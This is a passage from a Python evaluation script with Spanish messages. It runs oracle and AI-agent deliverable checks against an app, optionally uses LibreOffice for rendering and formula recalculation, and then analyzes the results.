        sof = Soffice(base, enabled=not args.no_soffice)
        run.summary({"entregables": len(ds), "banco_total": len(deliverables()), "soffice": sof.bin or "no disponible", "modelos": models})
        if not sof.bin and not args.no_soffice:
            run.finding("aviso", "soffice (LibreOffice) no encontrado: se omiten el render ajeno, el recálculo de fórmulas y el conteo de páginas. Instálalo con `brew install --cask libreoffice` y repite.")
        n = args.n or (1 if args.profile == "quick" or args.fake else 2)
        use_sof = bool(sof.bin)
        # oráculo: perfecto por construcción. En --fake son los casos principales; con modelo real, es el control de los verificadores.
        ostore = ArtifactStore(base / "oracle_store")
        for d in ds:
            csvroot = base / "oracle_ws"
            csvroot.mkdir(exist_ok=True)
            (csvroot / "ventas.csv").write_text(ventas_csv(), encoding="utf-8")
            try:
                art = create_oracle(ostore, d)
            except Exception as exc:                                    # noqa: BLE001
                run.case(f"{'' if args.fake else 'verificador_'}{d['id']}#0", ok=False, detail=f"el oráculo no pudo crear el artefacto: {type(exc).__name__}: {exc}", tags={"group": d["kind"], "model": "oracle", "task": d["id"], "source": "oracle"})
                continue
            verify_deliverable(run, d, art, ostore, base / "oracle_files", sof, use_sof and (args.fake or args.profile == "full"), 0, "oracle", "oracle", {}, csvroot, prefix="" if args.fake else "verificador_")
        importer_cases(run, base / "imp")
        product_limit_cases(run, base / "lim")
        app = _r3.App(env.base, tmp=base / "app", app_url=args.app_url)
        try:
            app.start()
            store = ArtifactStore(app.data / "artifacts")
            if args.fake:
                smoke_job(run, app, models[0])
            else:
                for model in models:
                    for d in ds:
                        for rep in range(n):
                            agent_deliver(run, app, store, base, base / "agent_files", sof, use_sof, model, d, rep)
        finally:
            app.stop()
        analyze(run, models if not args.fake else ["oracle"])
    return rt.module_main(MODULE, body, argv, extra)


if __name__ == "__main__":
    sys.exit(main())
